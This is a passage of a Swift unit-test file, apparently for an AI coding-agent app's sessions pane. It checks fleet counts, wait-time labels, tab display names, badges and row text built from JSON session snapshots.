    }
}

runner.suite("chat-header-state") {
    let now = Date(timeIntervalSince1970: 5_000_000)
    runner.test("a tab waiting on a job reads as waiting, with the label and the age (R2-06: the orb said idle)") {
        let i = ChatHeaderState.indicator(row: .waiting, waitLabel: "gated commit", waitingSince: now.addingTimeInterval(-12 * 60), now: now)
        runner.expect(i.kind, equals: .waiting, "kind")
        runner.expect(i.label, equals: "Waiting on gated commit \u{B7} 12 min", "label")
        runner.expect(!i.animates, "waiting is still")
    }
    runner.test("every row state has its own word") {
        func k(_ s: SessionRowState) -> ChatHeaderState.Indicator { ChatHeaderState.indicator(row: s, waitLabel: nil, waitingSince: nil, now: now) }
        runner.expect(k(.working).kind, equals: .working, "working")
        runner.expect(k(.working).animates, "working may animate")
        runner.expect(k(.needsYou(2)).label, equals: "Needs you (2)", "needs you")
        runner.expect(k(.finished).label, equals: "Finished, not reviewed", "finished")
        runner.expect(k(.failed).kind, equals: .failed, "failed")
        runner.expect(k(.interrupted).label, equals: "Cut off, can resume", "interrupted")
        runner.expect(k(.idle).label, equals: "Idle", "idle")
        runner.expect(k(.done).kind, equals: .idle, "done is quiet")
        runner.expect(k(.waiting).label, equals: "Waiting", "waiting with nothing known")
    }
    runner.test("the optional large orb's caption agrees with the row: waiting says waiting, a working tab says the brain's word") {
        let wait = ChatHeaderState.orbCaption(row: .waiting, brainName: "idle", waitLabel: "gated commit", waitingSince: nil, now: now)
        runner.expect(wait, equals: "waiting on gated commit", "waiting wins over the brain's idle")
        runner.expect(ChatHeaderState.orbCaption(row: .working, brainName: "thinking", waitLabel: nil, waitingSince: nil, now: now), equals: "thinking", "working: the brain's word")
        runner.expect(ChatHeaderState.orbCaption(row: .idle, brainName: "idle", waitLabel: nil, waitingSince: nil, now: now), equals: "idle", "idle")
        runner.expect(ChatHeaderState.orbCaption(row: .finished, brainName: "idle", waitLabel: nil, waitingSince: nil, now: now), equals: "finished, not reviewed", "finished")
    }
    runner.test("the large orb is off by default, once: an old saved layout is switched off a single time, then respected") {
        let first = BrainOrbDefault.migrate(brainOn: true, alreadyMigrated: false)
        runner.expect(first.brainOn, equals: false, "switched off")
        runner.expect(first.migrated, equals: true, "recorded")
        let later = BrainOrbDefault.migrate(brainOn: true, alreadyMigrated: true)
        runner.expect(later.brainOn, equals: true, "a person who turned it back on keeps it")
        runner.expect(BrainOrbDefault.migrate(brainOn: false, alreadyMigrated: false).brainOn, equals: false, "already off")
    }
}

runner.suite("session-fleet") {
    let now = Date(timeIntervalSince1970: 2_000_000)
    func ago(_ minutes: Double) -> Date { now.addingTimeInterval(-minutes * 60) }

    runner.test("counts are per derived state, and the total is every row") {
        let c = SessionFleet.counts([.working, .waiting, .waiting, .needsYou(2), .idle, .done, .failed, .draft])
        runner.expect(c, equals: FleetCounts(total: 8, working: 1, waiting: 2, needsYou: 1, attention: 1), "a session with two confirms is one session that needs you")
        runner.expect(SessionFleet.counts([]), equals: FleetCounts(total: 0, working: 0, waiting: 0, needsYou: 0), "empty")
    }
    runner.test("the summary reads in full, drops zero parts, and degrades without cutting a word") {
        let c = FleetCounts(total: 11, working: 2, waiting: 5, needsYou: 1)
        runner.expect(SessionFleet.summary(c, detail: .full), equals: "11 tabs \u{B7} 2 working \u{B7} 5 waiting \u{B7} 1 needs you", "full")
        runner.expect(SessionFleet.summary(c, detail: .compact), equals: "2 working \u{B7} 5 waiting \u{B7} 1 needs you", "compact drops the total")
        runner.expect(SessionFleet.summary(c, detail: .minimal), equals: "1 needs you", "minimal is the one thing that needs a person")
        let quiet = FleetCounts(total: 1, working: 0, waiting: 3, needsYou: 0)
        runner.expect(SessionFleet.summary(quiet, detail: .full), equals: "1 tab \u{B7} 3 waiting", "zero parts vanish, one tab is singular")
        runner.expect(SessionFleet.summary(quiet, detail: .minimal), equals: "3 waiting", "minimal falls back to waiting")
        let idle = FleetCounts(total: 4, working: 0, waiting: 0, needsYou: 0)
        runner.expect(SessionFleet.summary(idle, detail: .full), equals: "4 tabs", "all idle")
        runner.expect(SessionFleet.summary(idle, detail: .compact), equals: "4 tabs", "compact never reads empty while tabs exist")
        runner.expect(SessionFleet.summary(idle, detail: .minimal), equals: "", "minimal is silent when nothing needs anyone")
        runner.expect(SessionFleet.summary(FleetCounts(total: 0, working: 0, waiting: 0, needsYou: 0), detail: .full), equals: "", "no tabs, no segment")
    }
    runner.test("a wait's duration is whole minutes, then hours, and never rounds up into a longer one") {
        runner.expect(SessionWait.duration(since: ago(0.2), now: now), equals: "<1 min", "seconds")
        runner.expect(SessionWait.duration(since: ago(46), now: now), equals: "46 min", "minutes")
        runner.expect(SessionWait.duration(since: ago(59.9), now: now), equals: "59 min", "truncates, not rounds")
        runner.expect(SessionWait.duration(since: ago(72), now: now), equals: "1 h 12 min", "hours and minutes")
        runner.expect(SessionWait.duration(since: ago(120), now: now), equals: "2 h", "exact hours")
        runner.expect(SessionWait.duration(since: ago(60 * 27), now: now), equals: "1 d 3 h", "days")
        runner.expect(SessionWait.duration(since: now.addingTimeInterval(30), now: now), equals: "<1 min", "a clock that ran ahead is not negative")
    }
    runner.test("the label is the feed's own words, one line, with a plain fallback by kind") {
        runner.expect(SessionWait.label(kind: "job", label: "  gated commit: page size\n(step 1) "), equals: "gated commit: page size (step 1)", "trimmed, one line")
        runner.expect(SessionWait.label(kind: "job", label: nil), equals: "Waiting on a job", "no label, job")
        runner.expect(SessionWait.label(kind: "wakeup", label: "   "), equals: "Waiting on a wakeup", "blank label, wakeup")
        runner.expect(SessionWait.label(kind: "mystery", label: nil), equals: "Waiting", "an unknown kind says only what is known")
    }
    runner.test("a wait is long past the threshold, and one with no start time is never called long") {
        runner.expect(!SessionWait.isLong(since: ago(14), now: now), "14 min is ordinary")
        runner.expect(SessionWait.isLong(since: ago(15), now: now), "15 min is the line")
        runner.expect(!SessionWait.isLong(since: nil, now: now), "unknown start")
    }
    runner.test("an entry is on a long wait only while it waits, from the feed's own start time") {
        var e = SessionEntry(id: "s")
        runner.expect(!e.isLongWait(now: now), "not waiting")
        e.waitingOn = .init(kind: "job", label: "x", since: "1970-01-24T03:33:20.000Z")
        runner.expect(e.waitSince, equals: SessionLedger.parseISO("1970-01-24T03:33:20.000Z"), "parsed start")
        runner.expect(e.isLongWait(now: (e.waitSince ?? now).addingTimeInterval(16 * 60)), "16 minutes in")
        runner.expect(!e.isLongWait(now: (e.waitSince ?? now).addingTimeInterval(60)), "1 minute in")
    }
    runner.test("oldest wait first; an unknown start goes last; ties keep their order") {
        let items: [(id: String, since: Date?)] = [("a", ago(3)), ("b", nil), ("c", ago(46)), ("d", ago(3)), ("e", ago(20))]
        runner.expect(SessionWait.oldestFirst(items, since: { $0.since }).map(\.id), equals: ["c", "e", "a", "d", "b"], "order")
    }
    // S-01 — the wait lives only in the snapshot; nothing in the feed restates it
    // once a turn has come and gone, so a turn ending must trigger a re-read.
    runner.test("a turn ending asks for a fresh snapshot; the other events do not") {
        runner.expect(SessionLedger.restatesWait(after: .ended(sessionId: "s", turnId: "t", outcome: .completed, costUsd: nil)), "ended")
        runner.expect(!SessionLedger.restatesWait(after: .registered(sessionId: "s", turnId: "t", kind: nil, startedAt: 0)), "registered clears the wait itself")
        runner.expect(!SessionLedger.restatesWait(after: .activity(sessionId: "s", turnId: "t", state: .writing, tool: nil)), "activity")
        runner.expect(SessionLedger.restatesWait(after: .attached), "attached: what happened while the stream was down is only in the rows (ADR-0146)")
    }
    runner.test("S-01 as measured: a wait that a snapshot set is gone after one turn, until the next snapshot says it again") {
        var l = SessionLedger()
        let rows = SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"w","state":"waiting","waitingOn":{"kind":"job","label":"gated commit","since":"2026-11-24T18:22:30.489Z"}}]}"#.utf8))!
        l.apply(snapshot: rows, now: Date())
        runner.expect(SessionRowStateDeriver.derive(l["w"]!), equals: SessionRowState.waiting, "waiting after the snapshot")
        l.apply(.registered(sessionId: "w", turnId: "t", kind: "wakeup", startedAt: 0), now: Date())
        l.apply(.ended(sessionId: "w", turnId: "t", outcome: .completed, costUsd: nil), now: Date())
        runner.expect(SessionRowStateDeriver.derive(l["w"]!), equals: SessionRowState.idle, "the feed alone leaves it idle (the bug)")
        l.apply(snapshot: rows, now: Date())
        runner.expect(SessionRowStateDeriver.derive(l["w"]!), equals: SessionRowState.waiting, "the re-read restores it")
    }
}

// ─── UX review round 2, group A+B: the fleet, one name, rows a person can scan ───

runner.suite("fleet-members-r2-01") {
    // The rows the sidecar returned on 2026-11-24 at 20:46 UTC, reduced to what the fleet reads:
    // 11 persisted open tabs, and sessions the feed reports that are NOT tabs.
    let feed = """
    {"rows":[
     {"marvinSessionId":"alpha","state":"working","turn":{"turnId":"t1","kind":"machine","startedAt":"2026-11-24T20:45:20.866Z"}},
     {"marvinSessionId":"beta","state":"waiting","waitingOn":{"kind":"job","label":"gated commit","since":"2026-11-24T20:30:00.000Z"}},
     {"marvinSessionId":"gamma","state":"waiting","waitingOn":{"kind":"job","label":"gated commit","since":"2026-11-24T20:31:00.000Z"}},
     {"marvinSessionId":"r1","state":"waiting","waitingOn":{"kind":"job","label":"gated commit 3","since":"2026-11-24T20:37:19.000Z"}},
     {"marvinSessionId":"lane","state":"waiting","waitingOn":{"kind":"job","label":"gated commit","since":"2026-11-24T20:37:07.000Z"}},
     {"marvinSessionId":"t12a","state":"waiting","waitingOn":{"kind":"job","label":"gated commit rerun","since":"2026-11-24T20:36:00.000Z"}},
     {"marvinSessionId":"t80","state":"done","lastTurn":{"turnId":"x","endedAt":"2026-11-24T10:00:00.000Z","outcome":"completed","marker":"scope-met"}},
     {"marvinSessionId":"idle1","state":"idle"},
     {"marvinSessionId":"gone","state":"waiting","worktree":{"slug":"g","branch":"marvin/tab/g","state":"merged","commits":1,"dirty":false,"closed":true},"waitingOn":{"kind":"job","label":"x","since":"2026-11-24T20:00:00.000Z"}}
    ]}
    """
    let now = SessionLedger.parseISO("2026-11-24T20:46:44.000Z")!
    var ledger = SessionLedger()
    ledger.apply(snapshot: SessionWatchRowWire.decodeSnapshot(Data(feed.utf8))!, now: now)
    let openTabs = ["r1", "lane", "t12a", "idle1"]
    func state(_ e: SessionEntry) -> SessionRowState { SessionRowStateDeriver.derive(e) }

    runner.test("the old rule (open tabs plus a running turn) lost two of the five waiting sessions") {
        var old = openTabs
        for (id, e) in ledger.entries where e.isLive && !old.contains(id) { old.append(id) }
        let waiting = old.filter { state(ledger[$0]!) == .waiting }.count
        runner.expect(waiting, equals: 3, "the pane showed 3 waiting while the feed said 5 (the measured failure)")
    }
    runner.test("every session that waits, works, needs the person or finished is in the fleet, tab or not") {
        let ids = SessionFleet.memberIds(openTabs: openTabs, entries: Array(ledger.entries.values), state: state)
        runner.expect(Array(ids.prefix(4)), equals: openTabs, "open tabs keep their strip order, first")
        runner.expect(Set(ids), equals: ["r1", "lane", "t12a", "idle1", "alpha", "beta", "gamma"], "the working one and both waiting ones with no tab join; a done one and a closed one do not")
        runner.expect(ids.filter { !openTabs.contains($0) }, equals: ["alpha", "beta", "gamma"], "sessions with no tab follow in a stable order")
        let c = SessionFleet.counts(ids.map { state(ledger[$0]!) })
        runner.expect(c.waiting, equals: 5, "all five waiting sessions are counted")
        runner.expect(c.working, equals: 1, "and the working one")
    }
    runner.test("a session with no tab stays after its turn ends: that is the moment it used to vanish") {
        var l = ledger
        l.apply(.ended(sessionId: "alpha", turnId: "t1", outcome: .completed, costUsd: nil), now: now)
        l.apply(snapshot: SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"alpha","state":"waiting","waitingOn":{"kind":"job","label":"gated commit","since":"2026-11-24T20:46:00.000Z"}}]}"#.utf8))!, now: now)
        let ids = SessionFleet.memberIds(openTabs: openTabs, entries: Array(l.entries.values), state: state)
        runner.expect(ids.contains("alpha"), "working to waiting does not drop it")
    }
    runner.test("failed, cut off and finished-unreviewed sessions with no tab are kept; idle, done, draft and closed are not") {
        for (s, keep) in [(SessionRowState.failed, true), (.interrupted, true), (.finished, true), (.needsYou(1), true),
                          (.idle, false), (.done, false), (.draft, false)] {
            runner.expect(s.staysInFleetWithoutTab, equals: keep, "\(s)")
        }
        var closed = SessionEntry(id: "c")
        closed.closedAt = now
        closed.waitingOn = .init(kind: "job")
        runner.expect(SessionFleet.memberIds(openTabs: [], entries: [closed], state: state), equals: [], "a tab the person closed is history, whatever it waits on")
    }
    runner.test("a session the sidecar no longer lists (closed from another client) leaves the fleet instead of waiting forever") {
        var waiting = SessionEntry(id: "w"); waiting.waitingOn = .init(kind: "job")
        var live = SessionEntry(id: "l"); live.liveTurnId = "t"
        var closed = SessionEntry(id: "c"); closed.closedAt = now
        let tab = SessionEntry(id: "tab")
        let draft = SessionEntry(id: "d")
        let gone = SessionFleet.vanished(entries: [waiting, live, closed, tab, draft], openTabs: ["tab"], inSnapshot: [])
        runner.expect(Set(gone), equals: ["w", "d"], "an unlisted waiting session and a never-listed one; a live turn, a closed one and an open tab stay")
        runner.expect(SessionFleet.vanished(entries: [waiting], openTabs: [], inSnapshot: ["w"]), equals: [], "listed means present")
    }
    runner.test("a tab whose session was closed elsewhere reads as history; the one on screen stays, a running one too") {
        func rows(_ json: String) -> [SessionWatchRowWire] { SessionWatchRowWire.decodeSnapshot(Data("{\"rows\":[\(json)]}".utf8))! }
        let asks = #""attention":{"kind":"prose-question","excerpt":"Which one?"}"#
        let at = #""closedAt":"2026-11-20T10:00:00.000Z""#
        var l = SessionLedger()
        l.apply(snapshot: rows(#"""
        {"marvinSessionId":"old","state":"awaiting-you",\#(asks),\#(at)},
        {"marvinSessionId":"seen","state":"idle",\#(at)},
        {"marvinSessionId":"runs","state":"working","turn":{"turnId":"t","kind":"wakeup"},\#(at)},
        {"marvinSessionId":"open","state":"awaiting-you",\#(asks)}
        """#), now: now)
        let tabs = ["old", "seen", "runs", "open"]
        runner.expect(l["old"]?.closedAt, equals: SessionLedger.parseISO("2026-11-20T10:00:00.000Z"), "the row's own time")
        runner.expect(l["old"]?.attention == nil && l["old"]?.needsYou == 0, "a closed session asks for nothing")
        runner.expect(l["open"]?.needsYou, equals: 1, "an open one does, and a row without the field changes nothing")
        runner.expect(l["open"]?.closedAt == nil && l["runs"]?.closedAt == nil, "neither is closed")
        runner.expect(SessionFleet.closedTabs(openTabs: tabs, onScreen: "seen") { l[$0] }, equals: ["old"], "not the one on screen")
        runner.expect(SessionFleet.closedTabs(openTabs: tabs, onScreen: "open") { l[$0] }, equals: ["old", "seen"], "once it is left, it goes too")
        runner.expect(SessionFleet.memberIds(openTabs: tabs, entries: Array(l.entries.values), state: state), equals: ["runs", "open"], "nor do they count in the fleet")
        l.apply(.registered(sessionId: "seen", turnId: "t2", kind: "human", startedAt: now.timeIntervalSince1970 * 1000), now: now)
        runner.expect(SessionFleet.closedTabs(openTabs: tabs, onScreen: nil) { l[$0] }, equals: ["old"], "a message opens it again")
        l.apply(snapshot: rows(#"{"marvinSessionId":"old","state":"idle"}"#), now: now)
        runner.expect(l["old"]?.isClosed, equals: true, "a row without the field does not open it")
    }
    runner.test("a session in the fleet that is also a tab is listed once") {
        let ids = SessionFleet.memberIds(openTabs: ["r1", "r1"], entries: Array(ledger.entries.values), state: state)
        runner.expect(ids.filter { $0 == "r1" }.count, equals: 1, "once")
    }
}

runner.suite("fleet-signals-r2-03") {
    let t0 = SessionLedger.parseISO("2026-11-24T20:00:00.000Z")!
    func after(_ minutes: Double) -> Date { t0.addingTimeInterval(minutes * 60) }

    runner.test("counts know how many waits are long and how many results nobody has looked at") {
        let items = [
            FleetItem(state: .waiting, waitingSince: t0),
            FleetItem(state: .waiting, waitingSince: after(10)),
            FleetItem(state: .waiting, waitingSince: nil),
            FleetItem(state: .finished), FleetItem(state: .finished), FleetItem(state: .done),
            FleetItem(state: .needsYou(1)), FleetItem(state: .working), FleetItem(state: .idle),
        ]
        let c = SessionFleet.counts(items, now: after(20))
        runner.expect(c.waiting, equals: 3, "waiting")
        runner.expect(c.longWaiting, equals: 1, "only the wait that began 20 min ago is long; 10 min and unknown are not")
        runner.expect(c.finishedUnreviewed, equals: 2, "two finished, not looked at")
        runner.expect(c.finished, equals: 2, "the older name still reads the same number")
        runner.expect(c.total, equals: 9, "total")
        runner.expect(SessionFleet.counts(items, now: after(14)).longWaiting, equals: 0, "14 minutes is ordinary")
    }
    runner.test("the summary says how many waits are long; zero says nothing extra") {
        let c = FleetCounts(total: 6, working: 0, waiting: 5, needsYou: 0, finished: 1, longWaiting: 2)
        runner.expect(SessionFleet.summary(c, detail: .full), equals: "6 tabs \u{B7} 5 waiting (2 long) \u{B7} 1 finished", "full")
        runner.expect(SessionFleet.summary(c, detail: .minimal), equals: "5 waiting (2 long)", "minimal")
        let none = FleetCounts(total: 6, working: 0, waiting: 5, needsYou: 0, finished: 1)
        runner.expect(SessionFleet.summary(none, detail: .full), equals: "6 tabs \u{B7} 5 waiting \u{B7} 1 finished", "no long ones")
        runner.expect(SessionFleet.summary(FleetCounts(total: 3, working: 0, waiting: 0, needsYou: 0, finished: 3), detail: .compact), equals: "3 finished", "results reach the compact bar (the minimal one stays about people, as tested before)")
    }
    runner.test("the chip is quiet, then amber for a long wait, then orange for a person wanted") {
        runner.expect(SessionFleet.tone(FleetCounts(total: 4, working: 1, waiting: 2, needsYou: 0, finished: 1)), equals: .quiet, "ordinary waits and results are not alarms")
        runner.expect(SessionFleet.tone(FleetCounts(total: 4, working: 0, waiting: 2, needsYou: 0, longWaiting: 1)), equals: .longWait, "a long wait")
        runner.expect(SessionFleet.tone(FleetCounts(total: 4, working: 0, waiting: 2, needsYou: 1, longWaiting: 1)), equals: .needsYou, "needs-you wins")
    }
    runner.test("the rail badge counts needs-you, finished-unreviewed and long waits, and needs-you's colour wins") {
        runner.expect(SessionFleet.badge(FleetCounts(total: 5, working: 1, waiting: 3, needsYou: 0)), equals: nil, "nothing to look at, no badge")
        let onlyFinished = SessionFleet.badge(FleetCounts(total: 5, working: 0, waiting: 0, needsYou: 0, finished: 3))
        runner.expect(onlyFinished?.count, equals: 3, "three results")
        runner.expect(onlyFinished?.tone, equals: .review, "blue family when only results")
        let mixed = SessionFleet.badge(FleetCounts(total: 9, working: 0, waiting: 4, needsYou: 1, finished: 2, longWaiting: 3))
        runner.expect(mixed?.count, equals: 6, "1 + 2 + 3")
        runner.expect(mixed?.tone, equals: .urgent, "needs-you wins")
        let longOnly = SessionFleet.badge(FleetCounts(total: 9, working: 0, waiting: 4, needsYou: 0, finished: 0, longWaiting: 2))
        runner.expect(longOnly?.tone, equals: .urgent, "a long wait is urgent, not a result")
        runner.expect(mixed?.help, equals: "1 needs you \u{B7} 2 finished, not reviewed \u{B7} 3 long waits", "the tooltip names every part")
        runner.expect(longOnly?.help, equals: "2 long waits", "and only the parts that are there")
    }
    runner.test("the chip's tooltip says what the colours and counts mean") {
        let c = FleetCounts(total: 6, working: 0, waiting: 5, needsYou: 0, finished: 1, longWaiting: 2)
        let help = SessionFleet.help(c)
        runner.expect(help.contains("6 tabs"), "starts with the summary")
        runner.expect(help.contains("15 minutes"), "names the line for a long wait")
        runner.expect(help.contains("not been opened"), "says what finished means")
        runner.expect(help.contains("Click to open Sessions"), "and what a click does")
    }
}

runner.suite("session-display-name-r2-02") {
    runner.test("a name repeated in a heading is said once") {
        runner.expect(SessionTabTitle.display("# T12a T12a: v2.0 batch from the backlog status of 01.06", maxLength: 40), equals: "T12a: v2.0 batch from the backlog\u{2026}", "the measured case")
        runner.expect(SessionTabTitle.display("PAGE-SIZE PAGE-SIZE limit", maxLength: 40), equals: "PAGE-SIZE limit", "an identifier-like repeat")
        runner.expect(SessionTabTitle.display("t12a T12A done", maxLength: 40), equals: "T12A done", "case does not hide a repeat")
        runner.expect(SessionTabTitle.display("it had had a fix", maxLength: 40), equals: "it had had a fix", "ordinary words that repeat are left alone")
        runner.expect(SessionTabTitle.display("V2 then V2", maxLength: 40), equals: "V2 then V2", "only neighbours collapse")
    }
    runner.test("one name from what the tab was opened with, then its title, then its branch, then its id") {
        let msg = "# T12a T12a: v2.0 batch from the backlog status of 01.06\n\nOwner, verbatim"
        runner.expect(SessionDisplayName.make(id: "2f7d3e37-456b", isDraft: false, firstMessage: msg, title: "briefs/v2/t12a-error-handling-cleanups.md", branch: "marvin/tab/x"),
                      equals: "T12a: v2.0 batch from the backlog\u{2026}", "the first message wins, as on the tab strip")
        runner.expect(SessionDisplayName.make(id: "2f7d3e37-456b", isDraft: false, firstMessage: nil, title: "briefs/v2/t12a-error-handling-cleanups.md", branch: nil),
                      equals: "t12a error handling cleanups", "a file path is never a name")
        runner.expect(SessionDisplayName.make(id: "2f7d3e37-456b", isDraft: false, firstMessage: "  ", title: nil, branch: "marvin/tab/fix-the-thing"),
                      equals: "fix the thing", "the branch, humanised")
        runner.expect(SessionDisplayName.make(id: "2f7d3e37-456b", isDraft: false, firstMessage: nil, title: nil, branch: nil), equals: "2f7d3e37", "the id prefix is the last resort")
        runner.expect(SessionDisplayName.make(id: "x", isDraft: true, firstMessage: "# hi", title: nil, branch: nil), equals: "New chat", "a draft")
        runner.expect(SessionDisplayName.make(id: "x", isDraft: false, firstMessage: "@/Users/a/b.png @/Users/a/c.png Fix the login bug", title: nil, branch: nil), equals: "Fix the login bug", "attachment mentions are dropped")
    }
    runner.test("the notification title is the same name") {
        runner.expect(TabNotificationTitle.make(entryTitle: "briefs/v2/t12a-error-handling-cleanups.md", isDraft: false, id: "2f7d3e37-456b"), equals: "t12a error handling cleanups", "a path title")
        runner.expect(TabNotificationTitle.make(entryTitle: "briefs/v2/t12a-error-handling-cleanups.md", isDraft: false, id: "2f7d3e37-456b",
                                                firstMessage: "# T12a T12a: v2.0 batch from the backlog status of 01.06"), equals: "T12a: v2.0 batch from the backlog\u{2026}", "with the first message, the tab strip's name")
    }
    runner.test("the restart banner names the tabs with the same short names") {
        runner.expect(SessionRestartTrace.message(titles: ["T12a: v2.0 batch\u{2026}", "R1 RELEASE-V20"]), equals: "A restart cut off 2 turns: T12a: v2.0 batch\u{2026}, R1 RELEASE-V20.", "unchanged shape")
    }
}

runner.suite("session-row-text-r2-11") {
    let t0 = SessionLedger.parseISO("2026-11-24T20:00:00.000Z")!
    func at(_ minutes: Double) -> Date { t0.addingTimeInterval(minutes * 60) }
    func entry(_ build: (inout SessionEntry) -> Void) -> SessionEntry {
        var e = SessionEntry(id: "2f7d3e37-456b")
        e.tree = SessionTreeWire(mode: .worktree, path: "/p/.marvin/worktrees/tab-x", branch: "marvin/tab/fix-the-thing")
        e.diff = SessionDiffSummary(added: 3411, removed: 76, files: 53)
        e.plan = SessionPlanProgress(done: 4, total: 5)
        e.graphUsage = SessionGraphUsage(graphCalls: 9, fileReads: 0, bashReads: 14, ratio: 1.6)
        e.skills = SessionSkills(required: ["ponytail", "pr-review"], used: ["pr-review"], missing: ["ponytail"])
        e.costUsd = 4.21
        build(&e)
        return e
    }

    runner.test("the hover card says how full the context is, when it matters") {
        let load = { (tokens: Int) in try? JSONDecoder().decode(SessionContextLoad.self, from: Data(#"{"tokens":\#(tokens),"window":200000}"#.utf8)) }
        let card = { (tokens: Int) in SessionRowText.details(.idle, entry { $0.context = load(tokens) }, now: at(1), name: "n", claim: nil, supervisorEnabled: false) }
        runner.expect(card(122_000).contains("ctx 122K / 200K \u{B7} High \u{2014} decisions getting slow"), "\(card(122_000))")
        runner.expect(!card(42_000).contains { $0.contains("ctx") }, "not before")
    }
    runner.test("the state sentence is short, starts with the state, and carries its own time") {
        runner.expect(SessionRowText.stateSentence(.needsYou(1), entry { _ in }, now: at(5)), equals: "Needs you", "needs you")
        runner.expect(SessionRowText.stateSentence(.needsYou(3), entry { _ in }, now: at(5)), equals: "Needs you (3)", "several")
        let w = entry { $0.waitingOn = .init(kind: "job", label: "gated commit", since: "2026-11-24T20:00:00.000Z") }
        runner.expect(SessionRowText.stateSentence(.waiting, w, now: at(12)), equals: "Waiting 12 min", "waiting, from the feed's own start")
        runner.expect(SessionRowText.stateSentence(.waiting, entry { _ in }, now: at(12)), equals: "Waiting", "no start, no invented time")
        let run = entry { $0.liveSince = t0 }
        runner.expect(SessionRowText.stateSentence(.working, run, now: at(4)), equals: "Working 4m", "working")
        let ended = entry { $0.lastTurnAt = t0 }
        runner.expect(SessionRowText.stateSentence(.finished, ended, now: at(6)), equals: "Finished 6m ago", "finished")
        runner.expect(SessionRowText.stateSentence(.done, ended, now: at(130)), equals: "Done 2h ago", "done")
        runner.expect(SessionRowText.stateSentence(.idle, ended, now: at(6)), equals: "Idle 6m", "idle")
        runner.expect(SessionRowText.stateSentence(.idle, entry { _ in }, now: at(6)), equals: "Idle", "idle with no turn")
        runner.expect(SessionRowText.stateSentence(.failed, ended, now: at(6)), equals: "Failed 6m ago", "failed")
        runner.expect(SessionRowText.stateSentence(.interrupted, ended, now: at(6)), equals: "Cut off", "cut off")
        runner.expect(SessionRowText.stateSentence(.draft, entry { _ in }, now: at(6)), equals: "New", "draft")
    }
    runner.test("ages read the way the rest of the pane reads them") {
        runner.expect(SessionRowText.ago(t0, now: at(0.5)), equals: "30s", "seconds")
        runner.expect(SessionRowText.ago(t0, now: at(59)), equals: "59m", "minutes")
        runner.expect(SessionRowText.ago(t0, now: at(60 * 25)), equals: "1d", "days")
        runner.expect(SessionRowText.ago(t0, now: at(-3)), equals: "0s", "a clock that ran ahead is not negative")
    }
    runner.test("line two is the one fact for the state, and never a metric") {
        let w = entry { $0.waitingOn = .init(kind: "job", label: " gated commit rerun after restart: baseline\n", since: "2026-11-24T20:00:00.000Z") }
        runner.expect(SessionRowText.keyFact(.waiting, w, now: at(12)), equals: "gated commit rerun after restart: baseline", "what it waits on, in the feed's words")
        runner.expect(SessionRowText.keyFact(.waiting, entry { $0.waitingOn = .init(kind: "job") }, now: at(1)), equals: "Waiting on a job", "no label, plain fallback")
        let c = entry { $0.pendingConfirms["u"] = PendingConfirmInfo(turnId: "t", toolUseId: "u", toolName: "Bash", excerpt: "git push origin main") }
        runner.expect(SessionRowText.keyFact(.needsYou(1), c, now: at(1)), equals: "Shell command: git push origin main", "what it asks to run")
        for (name, said) in [("mcp__marvin-control__worktree_merge", "Merge a worktree's branch"), ("Bash", "Shell command"), ("mcp__my-tools__item_add", "my-tools \u{B7} item add")] {
            let bare = entry { $0.pendingConfirms["u"] = PendingConfirmInfo(turnId: "t", toolUseId: "u", toolName: name, userOnly: false) }
            runner.expect(SessionRowText.keyFact(.needsYou(1), bare, now: at(1)), equals: "asks you to allow: \(said)", "no line of its own: reads right with a verb and with a name")
        }
        let q = entry { $0.attention = .init(kind: "prose-question", excerpt: "Shall I merge?") }
        runner.expect(SessionRowText.keyFact(.needsYou(1), q, now: at(1)), equals: "asked you a question", "a closing question")
        let cap = entry { $0.attention = .init(kind: "chain-cap", excerpt: "x") }
        runner.expect(SessionRowText.keyFact(.needsYou(1), cap, now: at(1)), equals: "Paused after 8 automatic turns. 1 plan step open.", "why it stopped and what is open")
        let live = entry { $0.liveTurnId = "t"; $0.activity = .tool; $0.activityTool = "Bash" }
        runner.expect(SessionRowText.keyFact(.working, live, now: at(1)), equals: "using Bash", "what a working tab is doing")
        let asks = entry { $0.liveTurnId = "t"; $0.activity = .tool; $0.activityTool = "mcp__marvin-graph__graph_lookup" }
        runner.expect(SessionRowText.keyFact(.working, asks, now: at(1)), equals: "using graph_lookup", "the name the transcript shows, without its server")
        runner.expect(SessionRowText.keyFact(.working, entry { $0.liveTurnId = "t" }, now: at(1)), equals: "running", "no activity yet")
        runner.expect(SessionRowText.keyFact(.finished, entry { _ in }, now: at(1)), equals: "53 files \u{B7} +3411 \u{2212}76", "what to review")
        let merged = entry { $0.worktree = .init(slug: "s", branch: "marvin/tab/x", state: "session", commits: 3, dirty: false, mergedInto: "main") }
        runner.expect(SessionRowText.keyFact(.done, merged, now: at(1)), equals: "merged into main; close the tab to reclaim the branch", "nothing to review once merged")
        runner.expect(SessionRowText.keyFact(.interrupted, entry { _ in }, now: at(1)), equals: "a restart cut off its last turn", "interrupted")
        runner.expect(SessionRowText.keyFact(.failed, entry { _ in }, now: at(1)), equals: "its last turn ended with an error", "failed")
        runner.expect(SessionRowText.keyFact(.idle, entry { _ in }, now: at(1)), equals: "4/5 steps", "idle shows its plan")
        runner.expect(SessionRowText.keyFact(.idle, entry { $0.plan = nil }, now: at(1)), equals: "53 files \u{B7} +3411 \u{2212}76", "or its changes")
        runner.expect(SessionRowText.keyFact(.idle, entry { $0.plan = nil; $0.diff = nil }, now: at(1)), equals: "own branch fix-the-thing", "or where it works")
        runner.expect(SessionRowText.keyFact(.idle, SessionEntry(id: "z"), now: at(1)), equals: "shared checkout", "no tree facts, still a fact")
        runner.expect(SessionRowText.keyFact(.draft, entry { _ in }, now: at(1)), equals: "no message sent yet", "draft")
        for s in [SessionRowState.waiting, .working, .finished, .done, .idle, .failed, .interrupted, .needsYou(1)] {
            let text = SessionRowText.keyFact(s, entry { $0.waitingOn = .init(kind: "job"); $0.liveTurnId = "t" }, now: at(1)) ?? ""
            runner.expect(!text.contains("graph") && !text.contains("skills") && !text.contains("$") && !text.contains("reads"), "no metric on the row for \(s)")
        }
    }
    runner.test("the hover card holds what left the row, and says own branch, not isolated") {
        let e = entry {
            $0.worktree = .init(slug: "s", branch: "marvin/tab/fix-the-thing", state: "session", commits: 21, dirty: true, behind: 2)
            $0.plan = SessionPlanProgress(done: 4, total: 5, lastTodoAt: "2026-11-24T19:00:00.000Z", seeded: true)
        }
        let lines = SessionRowText.details(.waiting, e, now: at(5), name: "Fix the thing", claim: "Finish the gate", supervisorEnabled: false)
        let text = lines.joined(separator: "\n")
        runner.expect(lines.first, equals: "Fix the thing", "the full name first")
